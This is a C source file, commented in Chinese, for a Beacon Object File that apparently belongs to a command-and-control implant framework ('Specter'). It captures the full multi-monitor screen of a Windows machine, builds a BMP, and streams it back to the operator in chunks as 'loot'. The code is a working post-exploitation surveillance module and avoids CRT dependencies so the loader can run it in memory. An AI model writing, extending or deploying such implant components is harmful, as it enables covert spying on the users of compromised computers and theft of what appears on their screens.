/*
 * screenshot.c —— 2510 截图 BOF（仅 Windows / Specter 加载）
 *
 * 为什么要有这支 BOF：2510 / 2600 / 2610 这类「跑一次拿一份结果」的命令搬进
 * BOF 后，agent 主循环只负责收发，平台 API 放进可替换的 .o 里；换抓屏方式、
 * 加多屏裁剪都不用重编 agent。
 *
 * 入口：void go(char *args, int len)
 *   截图没有参数，入参一律忽略（脚本页的 inline-execute 仍会塞一个空 params）。
 *   出参直接复用 2510 原生响应格式，小端：
 *     成功: [success=1 u32][len u32][BMP 全文件字节]
 *     失败: [success=0 u32][reason_len u32][reason utf8][error_code u32]
 *   这样 core 侧 dispatch/screenshot.rs 的解码器一行都不用改：分片重组出来的
 *   字节直接喂给原生 handle_screenshot_callback，落 loot、广播、终态行全部复用。
 *
 * 为什么这里自己拼 BMP 头：core 只按字节嗅探容器格式（ImageFormat::sniff），
 * 需要的是一个完整的 BMP 文件（14 字节文件头 + 40 位信息头 + 像素），
 * 而不是裸 DIB 像素。头字段全部按小端手写，不依赖结构体打包规则。
 *
 * 阻塞说明：抓屏是一次性同步调用，但整张图要切成很多片回传，每片前都查
 * SlJobStopRequested()，操作员点停止可立刻中断，不用等 25 MB 传完。
 *
 * 注意：这里刻意不用 malloc / memcpy / memset 等 CRT 函数。BOF 加载器只从
 * ntdll / kernel32 / gdi32 / user32 里按名字解析导入，msvcrt 不在列表里；
 * 一旦编译器把循环优化成 memcpy 调用，就会变成 missing symbol，整支 BOF 加载
 * 失败。所以内存一律 GlobalAlloc / GlobalFree，整块拷贝用 __movsb（内联
 * rep movsb 指令，零依赖），结构体也逐个字段赋值，不做整体清零。
 */

#include <windows.h>
#include <stdint.h>
#include <intrin.h>

/* 本项目桥接导出，由 Specter 的 coffeeldr 按 __imp_ 前缀解析。
 * len 用 uintptr_t 与 Rust 侧 usize 对齐（见 beacon_api.rs 的 sl_emit_chunk）。 */
__declspec(dllimport) int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total,
                                          const void *buf, uintptr_t len);
__declspec(dllimport) int32_t SlJobStopRequested(void);

/* 分片种类 = 2510 命令号，core 侧按这个值路由到截图解码器。 */
#define SCREENSHOT_CHUNK_KIND 2510u

/* 单条回调承载的字节数：与剪贴板 BOF 保持一致，32 KiB 足够小，
 * 不会让传输循环一次卡太久，也让 core 的重组表不至于瞬间吃到 25 MB。 */
#define SCREENSHOT_CHUNK_BYTES (32u * 1024u)

/* BMP 文件头固定 14 字节：2 类型 + 4 文件大小 + 2 保留 + 2 保留 + 4 像素偏移。 */
#define BMP_FILE_HEADER_SIZE 14u

/* BITMAPINFOHEADER 固定 40 字节。 */
#define BMP_INFO_HEADER_SIZE 40u

/* 像素数据起点，同时也是 bfOffBits 的取值。 */
#define BMP_PIXELS_OFFSET (BMP_FILE_HEADER_SIZE + BMP_INFO_HEADER_SIZE)

/* 24 位真彩：每像素 3 字节，行按 4 字节对齐。 */
#define BMP_BITS_PER_PIXEL 24u

/* 与 2510 原生响应的 success 字段取值一致。 */
#define SCREENSHOT_SUCCESS 1u
#define SCREENSHOT_FAILURE 0u

/* 失败原因里最多带多少字节的说明文字；本文件里的原因都是短字面量，
 * 这个上限只是防越界，不参与业务判断。 */
#define SCREENSHOT_REASON_MAX 256u

static void write_u16_le(unsigned char *p, uint32_t value)
{
    p[0] = (unsigned char)(value & 0xFFu);
    p[1] = (unsigned char)((value >> 8) & 0xFFu);
}

static void write_u32_le(unsigned char *p, uint32_t value)
{
    p[0] = (unsigned char)(value & 0xFFu);
    p[1] = (unsigned char)((value >> 8) & 0xFFu);
    p[2] = (unsigned char)((value >> 16) & 0xFFu);
    p[3] = (unsigned char)((value >> 24) & 0xFFu);
}

static size_t ascii_len(const char *text)
{
    size_t n = 0;
    while (text[n] != '\0' && n < (size_t)SCREENSHOT_REASON_MAX) {
        n++;
    }
    return n;
}

/* 把一段字节按 32 KiB 切片经 SlEmitChunk 送回 agent。
 * 中途被要求停止时直接放弃剩余片；core 侧 30 秒收不齐会丢弃该请求。 */
static void emit_bytes(const unsigned char *buf, size_t total_len)
{
    size_t chunk = (size_t)SCREENSHOT_CHUNK_BYTES;
    uint32_t total = (uint32_t)((total_len + chunk - 1) / chunk);
    if (total == 0) {
        /* 理论不会发生（最小响应也有 8 字节头），留着防 0 片死等。 */
        total = 1;
    }
    for (uint32_t seq = 0; seq < total; seq++) {
        if (SlJobStopRequested() != 0) {
            return;
        }
        size_t offset = (size_t)seq * chunk;
        size_t remain = total_len > offset ? total_len - offset : 0;
        size_t piece = remain > chunk ? chunk : remain;
        if (SlEmitChunk(SCREENSHOT_CHUNK_KIND, seq, total, buf + offset, (uintptr_t)piece) != 0) {
            return;
        }
    }
}

/* 构造失败响应 [0][len][reason][code] 并发送。
 * error_code 直接取调用点的 GetLastError()，core 会把它翻成可读名字。 */
static void emit_failure(const char *reason, uint32_t error_code)
{
    size_t reason_len = ascii_len(reason);
    size_t header_len = 4u + 4u;                 /* success + reason_len */
    size_t total_len = header_len + reason_len + 4u; /* + error_code */

    unsigned char *buf = (unsigned char *)GlobalAlloc(GMEM_FIXED, total_len);
    if (buf == NULL) {
        return;
    }

    write_u32_le(buf, SCREENSHOT_FAILURE);
    write_u32_le(buf + 4, (uint32_t)reason_len);
    __movsb(buf + header_len, (const unsigned char *)reason, reason_len);
    write_u32_le(buf + header_len + reason_len, error_code);

    emit_bytes(buf, total_len);
    GlobalFree(buf);
}

/* 构造成功响应 [1][len][BMP] 并发送；BMP 缓冲区由调用方负责释放。 */
static void emit_bmp(const unsigned char *bmp, size_t bmp_len)
{
    size_t total_len = 8u + bmp_len;
    unsigned char *buf = (unsigned char *)GlobalAlloc(GMEM_FIXED, total_len);
    if (buf == NULL) {
        emit_failure("分配发送缓冲区失败", (uint32_t)GetLastError());
        return;
    }

    write_u32_le(buf, SCREENSHOT_SUCCESS);
    write_u32_le(buf + 4, (uint32_t)bmp_len);
    __movsb(buf + 8, bmp, bmp_len);

    emit_bytes(buf, total_len);
    GlobalFree(buf);
}

/* 抓整块虚拟屏幕并回传 BMP。几何口径与 Specter 原生 capture_screenshot 一致：
 * 用虚拟屏（全部显示器合并）而不是主显示器，否则多屏机器只能拍到一角。 */
static void capture_and_emit(void)
{
    int origin_x = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int origin_y = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int height = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (width <= 0 || height <= 0) {
        emit_failure("虚拟屏幕尺寸无效", (uint32_t)GetLastError());
        return;
    }

    HDC screen_dc = GetDC(NULL);
    if (screen_dc == NULL) {
        emit_failure("GetDC(NULL) 失败", (uint32_t)GetLastError());
        return;
    }

    HDC mem_dc = CreateCompatibleDC(screen_dc);
    if (mem_dc == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        ReleaseDC(NULL, screen_dc);
        emit_failure("CreateCompatibleDC 失败", err);
        return;
    }

    /* 行宽按 4 字节对齐：(24 * width + 31) & ~31 再除以 8。 */
    uint32_t row_stride = ((BMP_BITS_PER_PIXEL * (uint32_t)width + 31u) & ~31u) / 8u;
    uint32_t pixel_bytes = row_stride * (uint32_t)height;
    uint32_t bmp_size = BMP_PIXELS_OFFSET + pixel_bytes;

    /* 逐个字段赋值而不是整体清零：结构体整体初始化在 /O2 下可能被编译器
     * 换成 memset 调用，那就会引入 CRT 依赖。 */
    BITMAPINFO bmi;
    bmi.bmiHeader.biSize = BMP_INFO_HEADER_SIZE;
    bmi.bmiHeader.biWidth = width;
    bmi.bmiHeader.biHeight = height;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = BMP_BITS_PER_PIXEL;
    bmi.bmiHeader.biCompression = BI_RGB;
    bmi.bmiHeader.biSizeImage = pixel_bytes;
    bmi.bmiHeader.biXPelsPerMeter = 0;
    bmi.bmiHeader.biYPelsPerMeter = 0;
    bmi.bmiHeader.biClrUsed = 0;
    bmi.bmiHeader.biClrImportant = 0;

    void *bits = NULL;
    HBITMAP bitmap = CreateDIBSection(screen_dc, &bmi, DIB_RGB_COLORS, &bits, NULL, 0);
    if (bitmap == NULL || bits == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        if (bitmap != NULL) {
            DeleteObject(bitmap);
        }
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("CreateDIBSection 失败", err);
        return;
    }

    /* SelectObject 失败时返回 HGDI_ERROR（(HGDIOBJ)-1），NULL 只在选区类对象时出现，
     * 两种都按失败处理，避免后面 BitBlt 往错误画布上画。 */
    HGDIOBJ old_obj = SelectObject(mem_dc, bitmap);
    if (old_obj == NULL || old_obj == (HGDIOBJ)(INT_PTR)-1) {
        uint32_t err = (uint32_t)GetLastError();
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("SelectObject 拒绝 DIB", err);
        return;
    }

    BOOL blt_ok = BitBlt(mem_dc, 0, 0, width, height, screen_dc, origin_x, origin_y, SRCCOPY);
    uint32_t blt_err = (uint32_t)GetLastError();

    if (blt_ok == 0) {
        /* 拷贝失败时绝不产出「只有 54 字节头」的坏 BMP：那会让 core 落一张
         * 打不开的图，比明确报错更难排查。 */
        SelectObject(mem_dc, old_obj);
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("BitBlt 拷贝屏幕失败", blt_err);
        return;
    }

    unsigned char *bmp = (unsigned char *)GlobalAlloc(GMEM_FIXED, bmp_size);
    if (bmp == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        SelectObject(mem_dc, old_obj);
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("分配位图缓冲区失败", err);
        return;
    }

    /* BITMAPFILEHEADER（14 字节）：'B''M' / 文件总长 / 两个保留字段 / 像素偏移。 */
    bmp[0] = 'B';
    bmp[1] = 'M';
    write_u32_le(bmp + 2, bmp_size);
    write_u16_le(bmp + 6, 0);
    write_u16_le(bmp + 8, 0);
    write_u32_le(bmp + 10, BMP_PIXELS_OFFSET);

    /* BITMAPINFOHEADER（40 字节）：高度保持正值，像素自下而上存放（BMP 惯例）。 */
    write_u32_le(bmp + 14, BMP_INFO_HEADER_SIZE);
    write_u32_le(bmp + 18, (uint32_t)width);
    write_u32_le(bmp + 22, (uint32_t)height);
    write_u16_le(bmp + 26, 1);
    write_u16_le(bmp + 28, BMP_BITS_PER_PIXEL);
    write_u32_le(bmp + 30, BI_RGB);
    write_u32_le(bmp + 34, pixel_bytes);
    write_u32_le(bmp + 38, 0);
    write_u32_le(bmp + 42, 0);
    write_u32_le(bmp + 46, 0);
    write_u32_le(bmp + 50, 0);

    __movsb(bmp + BMP_PIXELS_OFFSET, (const unsigned char *)bits, pixel_bytes);

    /* 先还原旧对象再删位图，顺序反了会把正在选中的对象删掉。 */
    SelectObject(mem_dc, old_obj);
    DeleteObject(bitmap);
    DeleteDC(mem_dc);
    ReleaseDC(NULL, screen_dc);

    emit_bmp(bmp, bmp_size);
    GlobalFree(bmp);
}

void go(char *args, int len)
{
    (void)args;
    (void)len;
    capture_and_emit();
}